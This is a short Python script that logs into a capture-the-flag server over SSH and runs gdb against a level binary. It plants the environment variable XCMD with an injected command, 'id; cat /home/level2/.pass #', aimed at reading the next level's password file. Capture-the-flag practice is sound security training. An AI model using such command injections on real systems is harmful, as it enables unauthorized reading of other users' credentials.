#!/usr/bin/env python3
import paramiko
cmd="gdb -q /levels/level1 -ex 'set pagination off' -ex 'set environment XCMD id; cat /home/level2/.pass #' -ex 'break *0x804843b' -ex 'run AAAA' -ex 'p getenv(\"XCMD\")' -ex 'x/s getenv(\"XCMD\")' -ex 'quit' 2>&1 | head -100"
c=paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
c.connect('challenges.ringzer0ctf.com',port=10080,username='level1',password='level1',timeout=12)
stdin, stdout, stderr=c.exec_command(cmd, timeout=20)
print(stdout.read().decode('latin-1','replace'))
print(stderr.read().decode('latin-1','replace'))
c.close()
